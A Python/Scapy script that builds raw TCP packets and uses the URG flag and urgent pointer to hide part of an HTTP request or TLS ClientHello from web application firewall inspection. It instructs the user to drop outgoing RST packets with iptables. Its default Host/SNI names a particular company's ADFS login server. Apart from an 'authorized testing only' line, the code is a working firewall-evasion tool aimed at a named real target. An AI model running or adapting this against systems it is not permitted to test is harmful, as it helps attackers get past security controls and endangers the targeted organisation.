#!/usr/bin/env python3
"""
TCP Out-of-Band (OOB) / Urgent Data Bypass Tester
-------------------------------------------------
Purpose: Use the TCP URG flag and Urgent Pointer to hide
         parts of the payload from WAF inspection.
Authorized testing only! (Requires sudo/root)
"""

import sys
import time
import argparse
from scapy.all import IP, TCP, Raw, send, sr1, sniff, conf

# Suppress Scapy warnings
conf.verb = 0

def test_oob_bypass(target, port, host, mode):
    print(f"[*] Target: {target}:{port}")
    print(f"[*] Host/SNI: {host}")
    print(f"[*] Mode: {mode}\n")

    # --- Important: Drop local RSTs so our raw connection doesn't get killed ---
    print("[!] Ensure you have run: sudo iptables -A OUTPUT -p tcp --tcp-flags RST RST -j DROP")
    time.sleep(1)

    sport = 40000 + (int(time.time()) % 10000)
    seq_num = 1000

    # 1. TCP 3-Way Handshake
    print("[*] Initiating TCP 3-way handshake...")
    ip_layer = IP(dst=target)
    syn = ip_layer / TCP(sport=sport, dport=port, flags="S", seq=seq_num)
    
    syn_ack = sr1(syn, timeout=3)
    if not syn_ack or not syn_ack.haslayer(TCP) or syn_ack[TCP].flags != "SA":
        print("[!] TCP Handshake failed.")
        return
    
    server_seq = syn_ack[TCP].seq
    seq_num += 1
    ack_num = server_seq + 1
    print(f"[+] SYN-ACK received. (Server Seq: {server_seq})")

    # Send ACK
    ack = ip_layer / TCP(sport=sport, dport=port, flags="A", seq=seq_num, ack=ack_num)
    send(ack)
    print("[+] TCP Connection Established.\n")

    # 2. Prepare Payload
    # For testing, we send a fake HTTP request. 
    # We will split it: Part 1 (Normal), Part 2 (Urgent Data), Part 3 (Normal)
    
    if mode == "http":
        part1 = b"GET /adfs/ls/?SAMLRequest="
        part2 = b"<URGENT_EVIL_PAYLOAD_OR_LARGE_DATA>" # Hidden from WAF
        part3 = b" HTTP/1.1\r\nHost: " + host.encode() + b"\r\nConnection: close\r\n\r\n"
    elif mode == "tls":
        # Simplified TLS ClientHello (Part 1: Headers, Part 2: SNI, Part 3: Padding)
        part1 = b"\x16\x03\x01\x00\x50\x01\x00\x00\x4c\x03\x03" + b"\x00"*32 + b"\x20" + b"\x00"*32
        part2 = b"\x00\x00\x00\x14\x00\x12\x00\x00\x0f" + host.encode() # SNI in OOB
        part3 = b"\x00\x02\x00\x2f\x01\x00"

    print(f"[*] Part 1 (Normal): {len(part1)} bytes")
    print(f"[*] Part 2 (Urgent): {len(part2)} bytes")
    print(f"[*] Part 3 (Normal): {len(part3)} bytes")

    # 3. Send Part 1 (Normal Data)
    print("[*] Sending Part 1 (Normal)...")
    pkt1 = ip_layer / TCP(sport=sport, dport=port, flags="PA", seq=seq_num, ack=ack_num) / Raw(load=part1)
    send(pkt1)
    seq_num += len(part1)
    time.sleep(0.2)

    # 4. Send Part 2 (Urgent Data)
    # Setting the URG flag (0x20) and setting urgptr
    print("[*] Sending Part 2 (Urgent Data)...")
    pkt2 = ip_layer / TCP(
        sport=sport, dport=port, 
        flags="PAU", # PSH, ACK, URG
        seq=seq_num, 
        ack=ack_num,
        urgptr=len(part2) # Urgent pointer points to the end of this data
    ) / Raw(load=part2)
    send(pkt2)
    seq_num += len(part2)
    time.sleep(0.2)

    # 5. Send Part 3 (Normal Data)
    print("[*] Sending Part 3 (Normal)...")
    pkt3 = ip_layer / TCP(sport=sport, dport=port, flags="PA", seq=seq_num, ack=ack_num) / Raw(load=part3)
    send(pkt3)

    # 6. Wait for Response
    print("\n[*] Waiting for response...")
    responses = sniff(filter=f"tcp and src host {target} and src port {port}", timeout=5, count=5)

    if not responses:
        print("[!] NO_RESPONSE. (WAF or Server dropped the packets).")
        return

    for pkt in responses:
        if pkt.haslayer(TCP):
            flags = pkt[TCP].flags
            if flags & 0x04: # RST
                print("[!] Result: TCP_RST (WAF blocked the connection).")
            elif flags & 0x10: # ACK
                print("[+] Result: TCP_ACK (Server accepted the stream).")
        if pkt.haslayer(Raw):
            data = pkt[Raw].load
            if data[0] == 0x16:
                print("[+] Result: TLS_HANDSHAKE (ServerHello received! Bypass Worked!)")
            elif data[0] == 0x15:
                print(f"[!] Result: TLS_ALERT (Level={data[5]}, Desc={data[6]})")
            else:
                print(f"[?] Result: DATA RECEIVED (First byte: 0x{data[0]:02x})")

if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("-t", "--target", required=True, help="Target IP")
    ap.add_argument("-p", "--port", type=int, default=443)
    ap.add_argument("-H", "--host", default="adfs.spacex.com", help="SNI / Host header")
    ap.add_argument("-m", "--mode", choices=["http", "tls"], default="http", 
                    help="Test HTTP (port 80) or TLS (port 443)")
    
    args = ap.parse_args()
    
    print("""
╔══════════════════════════════════════════════════════════════╗
║  TCP OOB Bypass Tester — Requires sudo (Raw Sockets)         ║
╚══════════════════════════════════════════════════════════════╝
""")
    test_oob_bypass(args.target, args.port, args.host, args.mode)
